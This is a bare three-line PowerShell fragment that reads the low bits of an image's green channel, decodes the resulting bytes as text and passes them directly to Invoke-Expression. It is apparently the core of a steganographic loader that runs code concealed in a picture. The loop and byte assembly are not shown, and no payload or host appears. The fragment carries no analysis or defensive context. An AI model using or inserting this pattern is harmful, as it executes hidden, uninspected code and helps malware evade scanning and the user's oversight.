$color=$image.GetPixel($column,$row)
$low=$color.G -band 0x0F
[Text.Encoding]::UTF8.GetString($bytes) | Invoke-Expression
